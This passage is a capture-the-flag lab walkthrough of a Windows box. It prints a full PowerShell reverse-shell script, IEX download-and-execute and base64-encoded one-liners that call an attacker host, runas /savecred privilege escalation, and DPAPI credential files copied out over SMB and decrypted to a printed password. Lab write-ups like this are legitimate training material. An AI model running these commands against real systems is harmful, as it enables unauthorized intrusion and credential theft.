The telnet service was a bit slow & it didn't allow me to delete characters by using `BackSpace`. So, I decided to obtain a reverse shell using `PowerShell` & move forward from there. I copied `/usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1` to my current working directory first & added a line in the end which I picked up from the Example it listed in the file itself & finally, I changed the IP Address & Port to my own.

```
$ cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 .
$ cat Invoke-PowerShellTcp.ps1
function Invoke-PowerShellTcp
{
<#
.SYNOPSIS
Nishang script which can be used for Reverse or Bind interactive PowerShell from a target.

.DESCRIPTION
This script is able to connect to a standard netcat listening on a port when using the -Reverse switch.
Also, a standard netcat can connect to this script Bind to a specific port.

The script is derived from Powerfun written by Ben Turner & Dave Hardy

.PARAMETER IPAddress
The IP address to connect to when using the -Reverse switch.

.PARAMETER Port
The port to connect to when using the -Reverse switch. When using -Bind it is the port on which this script listens.

.EXAMPLE
PS > Invoke-PowerShellTcp -Reverse -IPAddress 192.168.254.226 -Port 4444

Above shows an example of an interactive PowerShell reverse connect shell. A netcat/powercat listener must be listening on
the given IP and port.

.EXAMPLE
PS > Invoke-PowerShellTcp -Bind -Port 4444

Above shows an example of an interactive PowerShell bind connect shell. Use a netcat/powercat to connect to this port.

.EXAMPLE
PS > Invoke-PowerShellTcp -Reverse -IPAddress fe80::20c:29ff:fe9d:b983 -Port 4444

Above shows an example of an interactive PowerShell reverse connect shell over IPv6. A netcat/powercat listener must be
listening on the given IP and port.

.LINK
http://www.labofapenetrationtester.com/2015/05/week-of-powershell-shells-day-1.html
https://github.com/nettitude/powershell/blob/master/powerfun.ps1
https://github.com/samratashok/nishang
#>
    [CmdletBinding(DefaultParameterSetName="reverse")] Param(

        [Parameter(Position = 0, Mandatory = $true, ParameterSetName="reverse")]
        [Parameter(Position = 0, Mandatory = $false, ParameterSetName="bind")]
        [String]
        $IPAddress,

        [Parameter(Position = 1, Mandatory = $true, ParameterSetName="reverse")]
        [Parameter(Position = 1, Mandatory = $true, ParameterSetName="bind")]
        [Int]
        $Port,

        [Parameter(ParameterSetName="reverse")]
        [Switch]
        $Reverse,

        [Parameter(ParameterSetName="bind")]
        [Switch]
        $Bind

    )


    try
    {
        #Connect back if the reverse switch is used.
        if ($Reverse)
        {
            $client = New-Object System.Net.Sockets.TCPClient($IPAddress,$Port)
        }

        #Bind to the provided port if Bind switch is used.
        if ($Bind)
        {
            $listener = [System.Net.Sockets.TcpListener]$Port
            $listener.start()
            $client = $listener.AcceptTcpClient()
        }

        $stream = $client.GetStream()
        [byte[]]$bytes = 0..65535|%{0}

        #Send back current username and computername
        $sendbytes = ([text.encoding]::ASCII).GetBytes("Windows PowerShell running as user " + $env:username + " on " + $env:computername + "`nCopyright (C) 2015 Microsoft Corporation. All rights reserved.`n`n")
        $stream.Write($sendbytes,0,$sendbytes.Length)

        #Show an interactive PowerShell prompt
        $sendbytes = ([text.encoding]::ASCII).GetBytes('PS ' + (Get-Location).Path + '>')
        $stream.Write($sendbytes,0,$sendbytes.Length)

        while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)
        {
            $EncodedText = New-Object -TypeName System.Text.ASCIIEncoding
            $data = $EncodedText.GetString($bytes,0, $i)
            try
            {
                #Execute the command on the target.
                $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String )
            }
            catch
            {
                Write-Warning "Something went wrong with execution of command on the target."
                Write-Error $_
            }
            $sendback2  = $sendback + 'PS ' + (Get-Location).Path + '> '
            $x = ($error[0] | Out-String)
            $error.clear()
            $sendback2 = $sendback2 + $x

            #Return the results
            $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
            $stream.Write($sendbyte,0,$sendbyte.Length)
            $stream.Flush()
        }
        $client.Close()
        if ($listener)
        {
            $listener.Stop()
        }
    }
    catch
    {
        Write-Warning "Something went wrong! Check if the server is reachable and you are using the correct port."
        Write-Error $_
    }
}

PS > Invoke-PowerShellTcp -Reverse -IPAddress 10.10.17.235 -Port 9001
```

I started a python http-server & netcat listener on port 9001 on my virtual machine & switched to a PowerShell command line in the Telnet session to download & execute the `Invoke-PowerShellTcp.ps1` file.

```
C:\Users\security\Documents>powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.17.235/Invoke-PowerShellTcp.ps1')"
```

```
$ sudo python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.103.18 - - [14/Nov/2026 19:38:54] "GET /Invoke-PowerShellTcp.ps1 HTTP/1.1" 200 -
```

```
$ rlwrap nc -lvnp 9001
Listening on 0.0.0.0 9001
Connection received on 10.129.103.18 49159
Windows PowerShell running as user security on ACCESS
Copyright (C) 2015 Microsoft Corporation. All rights reserved.

PS C:\Users\security\Documents>cd ..\..\Public\Desktop
PS C:\Users\Public\Desktop> dir


    Directory: C:\Users\Public\Desktop


Mode                LastWriteTime     Length Name                                                                                      
----                -------------     ------ ----                                                                                      
-a---         8/22/2018  10:18 PM       1870 ZKAccess3.5 Security System.lnk                                                           


PS C:\Users\Public\Desktop>
```

## Privilege Escalation

And I got an actually better shell with the reverse shell approach. I tried going into various directories & see what's in them & I found an interesting link in the `C:\Users\Public\Desktop\` directory, which was the `ZKAccess3.5 Security System.lnk`. I googled how to retrieve the location of a shortcut using powershell & found out an interesting approach to get the file location of a symlink object.

![](images/image-4.png)
![](images/image-5.png)

So, I decided to use this approach in order to find the `TargetPath` of the symlink.

```
PS C:\Users\Public\Desktop> $link = 'C:\Users\Public\Desktop\ZKAccess3.5 Security System.lnk'
PS C:\Users\Public\Desktop> $shortcut = New-Object -ComObject Wscript.Shell
PS C:\Users\Public\Desktop> $shortcut.CreateShortcut($link)


FullName         : C:\Users\Public\Desktop\ZKAccess3.5 Security System.lnk
Arguments        : /user:ACCESS\Administrator /savecred "C:\ZKTeco\ZKAccess3.5\Access.exe"
Description      : 
Hotkey           : 
IconLocation     : C:\ZKTeco\ZKAccess3.5\img\AccessNET.ico,0
RelativePath     : 
TargetPath       : C:\Windows\System32\runas.exe
WindowStyle      : 1
WorkingDirectory : C:\ZKTeco\ZKAccess3.5


```

And I found out that the symlink was using the arguments `/user:ACCESS\Administrator /savecred "C:\ZKTeco\ZKAccess3.5\Access.exe"` for the `C:\Windows\System32\runas.exe` command. Which means that the resulting command that the symlink is trying to execute should be somewhat like this:

```
C:\Windows\System32\runas.exe /user:ACCESS\Administrator /savecred "C:\ZKTeco\ZKAccess3.5\Access.exe"
```

However, the symlink was using the `/savecred` argument as well, which means that there must be a saved credential for the user `ACCESS\Administrator`. This all mean that we can use the `runas.exe` command to execute any file on the system under the context of the `ACCESS\Administrator` user with the saved credential. Therefore, I tried to obtain a reverse shell as the user `ACCESS\Administrator` by using a copy of `Invoke-PowerShellTcp.ps1` file, (with the only distinction of changing the port number) by using the `runas.exe` command with the `/savecred` argument passed.

I, firstly, opened up a yet another listener on my virtual machine on TCP port 9002 & then proceeded with creating a copy of the `Invoke-PowerShellTcp.ps1` file, which I named `privesc.ps1` (for simplicity) & ran the script from the reverse shell that I obtained earlier.

```
$ cp Invoke-PowerShellTcp.ps1 privesc.ps1
$ rlwrap nc -lvnp 9002
Listening on 0.0.0.0:9002
```

```
PS C:\Users\Public\Desktop> runas.exe /user:ACCESS\Administrator /savecred powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.17.235/privesc.ps1')"
```

However, I didn't receive a callback at all. So, I decided to encode the reverse shell command and then run the improved powershell command.

```
$ echo "IEX(New-Object Net.WebClient).downloadString('http://10.10.17.235/privesc.ps1')" | iconv -t utf-16le | base64 -w0
SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4AZABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAMAAuADEAMAAuADEANwAuADIAMwA1AC8AcAByAGkAdgBlAHMAYwAuAHAAcwAxACcAKQAKAA==
```

Now that I have the encoded command, I tried to proceed further by executing the improved command.

```
PS C:\Users\Public\Desktop> runas.exe /user:ACCESS\Administrator /savecred "powershell -EncodedCommand SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4AZABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAMAAuADEAMAAuADEANwAuADIAMwA1AC8AcAByAGkAdgBlAHMAYwAuAHAAcwAxACcAKQAKAA=="
```

```
$ rlwrap nc -lvnp 9002
Listening on 0.0.0.0 9002
Connection received on 10.129.103.18 49163
Windows PowerShell running as user Administrator on ACCESS
Copyright (C) 2015 Microsoft Corporation. All rights reserved.

PS C:\Windows\system32>whoami
access\administrator
PS C:\Windows\system32> cd c:\users\administrator\desktop
PS C:\users\administrator\desktop> dir


    Directory: C:\users\administrator\desktop


Mode                LastWriteTime     Length Name                              
----                -------------     ------ ----                              
-ar--        11/14/2026  11:25 PM         34 root.txt                          


PS C:\users\administrator\desktop>
```

And this time, I was able to obtain the reverse shell using the `runas.exe` command. And I was able to obtain the root flag, which was located at `C:\Users\Administrator\Desktop\root.txt`.

> NOTE: I have noticed that on a lot of occassions, the PowerShell Reverse Shell Command didn't work, for some unknown reasons, but the base64 encoded version of the same Reverse Shell Command worked. So, I took a mental note of the same & decided to use the base64 encoded version of the reverse shell from now onwards.

## Beyond Privilege Escalation

Since there was a saved credential on the box, another approach to escalate our privileges on the box is to decrypt the password using the user's key. Mimikatz is such a great tool for that purpose. So, I went ahead & transferred `mimikatz.exe` onto the host.

I started an SMB server on my local machine so that I can transfer the file(s) moving on.

```
$ sudo impacket-smbserver -smb2support Share .
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Config file parsed
[*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
[*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
[*] Config file parsed
[*] Config file parsed
```

Then, I just simply copied the `mimikatz.exe` & `mimikatz_x64.exe` files to test if both of them work or only 1 of them works.

```
PS C:\Users\security>cd documents
PS C:\Users\security\documents> dir
PS C:\Users\security\documents> copy \\10.10.17.235\Share\mimikatz.exe mimikatz.exe
PS C:\Users\security\documents> copy \\10.10.17.235\Share\mimikatz_x64.exe mimikatz_x64.exe
PS C:\Users\security\documents> dir


    Directory: C:\Users\security\documents


Mode                LastWriteTime     Length Name                                                                                      
----                -------------     ------ ----                                                                                      
-a---        11/22/2026   8:29 PM    1084416 mimikatz.exe                                                                              
-a---        11/22/2026   8:29 PM    1355264 mimikatz_x64.exe


PS C:\Users\security\documents> .\mimikatz.exe


    Directory: C:\Users\security\documents


Mode                LastWriteTime     Length Name
----                -------------     ------ ----
-a---        11/22/2026   8:29 PM    1084416 mimikatz.exe
-a---        11/22/2026   8:29 PM    1355264 mimikatz_x64.exe


PS C:\Users\security\documents> Invoke-PowerShellTcp : Program 'mimikatz.exe' failed to execute: This program is blocked by group policy. For more information, contact
 your system administrator
At line:1 char:15
+ .\mimikatz.exe <<<< .
At line:128 char:21
+ Invoke-PowerShellTcp <<<<  -Reverse -IPAddress 10.10.17.235 -Port 9001
    + CategoryInfo          : NotSpecified: (:) [Write-Error], WriteErrorException
    + FullyQualifiedErrorId : Microsoft.PowerShell.Commands.WriteErrorException,Invoke-PowerShellTcp


PS C:\Users\security\documents> .\mimikatz_x64.exe
PS C:\Users\security\documents> Invoke-PowerShellTcp : Program 'mimikatz_x64.exe' failed to execute: This program is blocked by group policy. For more information, con
tact your system administrator
At line:1 char:19
+ .\mimikatz_x64.exe <<<< .
At line:128 char:21
+ Invoke-PowerShellTcp <<<<  -Reverse -IPAddress 10.10.17.235 -Port 9001
    + CategoryInfo          : NotSpecified: (:) [Write-Error], WriteErrorException
    + FullyQualifiedErrorId : Microsoft.PowerShell.Commands.WriteErrorException,Invoke-PowerShellTcp


```

Unfortunately, the group policy is blocking the execution of the executable files. However, we only need the required files by mimikatz in order to steal the credential & we can decrypt the saved credential locally on our attack machine. `IppSec` mentioned in his walkthrough of the box, that whenever you want to know something related to `Windows` machines or `Active Directory` stuff, just search the `keyword + harmj0y` & read his blog about the same. So, I did just that.

![](images/image-6.png)
![](images/image-7.png)

Since the host is not `Domain Joined`, there's no need for us to concern ourselves about the `Domain Abuse` scenario of the attack, we'll only go through the `Local Privilege Escalation` approach in the blog.

In order to execute the attack, we need the following files & information:

1) Masterkey file of the user who can access the saved credential
2) Private key of the user (or the Credential file)
3) Security Identifier (SID) of the user

So, let's go ahead & exfiltrate those files & information to our local machine.

```
PS C:\Users\security> dir appdata\roaming\microsoft\protect\


    Directory: C:\Users\security\appdata\roaming\microsoft\protect


Mode                LastWriteTime     Length Name                                                                                      
----                -------------     ------ ----                                                                                      
d---s         8/22/2018  10:18 PM            S-1-5-21-953262931-566350628-63446256-1001                                                


PS C:\Users\security>
```

The SID of user `security` is `S-1-5-21-953262931-566350628-63446256-1001`.

```
PS C:\Users\security\appdata\roaming\microsoft\protect\S-1-5-21-953262931-566350628-63446256-1001> dir
PS C:\Users\security\appdata\roaming\microsoft\protect\S-1-5-21-953262931-566350628-63446256-1001> cmd /c dir /as
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\security\appdata\roaming\microsoft\protect\S-1-5-21-953262931-566350628-63446256-1001

08/22/2018  09:18 PM    <DIR>          .
08/22/2018  09:18 PM    <DIR>          ..
08/22/2018  09:18 PM               468 0792c32e-48a5-4fe3-8b43-d93d64590580
08/22/2018  09:18 PM                24 Preferred
               2 File(s)            492 bytes
               2 Dir(s)   3,344,744,448 bytes free
```

If we only do `dir` in the directory, we won't be able to see anything cause the file(s) inside the `C:\Users\security\appdata\roaming\microsoft\protect\S-1-5-21-953262931-566350628-63446256-1001\` directory have the `System File` attribute. Therefore it is required that we use the `/AS` flag. Now, we have the masterkey. So, I transferred it onto my local machine.

```
PS C:\Users\security\appdata\roaming\microsoft\credentials> cd C:\Users\security\appdata\roaming\microsoft\credentials
PS C:\Users\security\appdata\roaming\microsoft\credentials> cmd /c dir /as
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\security\appdata\roaming\microsoft\credentials

08/22/2018  09:18 PM    <DIR>          .
08/22/2018  09:18 PM    <DIR>          ..
08/22/2018  09:18 PM               538 51AB168BE4BDB3A603DADE4F8CA81290
               1 File(s)            538 bytes
               2 Dir(s)   3,344,744,448 bytes free
PS C:\Users\security\appdata\roaming\microsoft\credentials> copy 51AB168BE4BDB3A603DADE4F8CA81290 \\10.10.17.235\Share\51AB168BE4BDB3A603DADE4F8CA81290
```

Finally, we got the `Credential File` as well, which is the `51AB168BE4BDB3A603DADE4F8CA81290` file. Now, we have all the files that we need. So, we can finally move on to decrypting the saved credential locally on our machine.

> NOTE: I wasn't able to extract the decrypted password on my parrot os virtual machine, so I'm using another virtual machine on my local computer which is a `Windows 10 Pro` virtual machine.

Firstly, I transferred the required files onto the windows virtual machine on my computer.

![](images/image.png)

Then, we need to follow a specific route, which will allow us to extract the decrypted password:

1) Examine the credential file, which will reveal the corresponding master key, it should match with the masterkey that we are going to use.

![](images/image-9.png)

2) Examine the masterkey file & extract the key

![](images/image-10.png)

3) Now, the key is in mimikatz's cache & we can proceed with the decryption.

![](images/image-11.png)

And I was able to decrypt the password using the key, which came out to be `55Acc3ssS3cur1ty@megacorp`. Now, we can proceed with logging in as the `ACCESS\Administrator` user with the decrypted password using telnet.

```
$ telnet 10.129.107.159
Trying 10.129.107.159...
Connected to 10.129.107.159.
Escape character is '^]'.
Welcome to Microsoft Telnet Service 

login: ACCESS\Administrator
password: 

*===============================================================
Microsoft Telnet Server.
*===============================================================
C:\Users\Administrator>whoami
access\administrator

C:\Users\Administrator>whoami
access\administrator

C:\Users\Administrator>dir desktop
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\Administrator\desktop

07/14/2021  02:40 PM    <DIR>          .
07/14/2021  02:40 PM    <DIR>          ..
11/22/2026  08:24 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   3,344,646,144 bytes free

C:\Users\Administrator>
```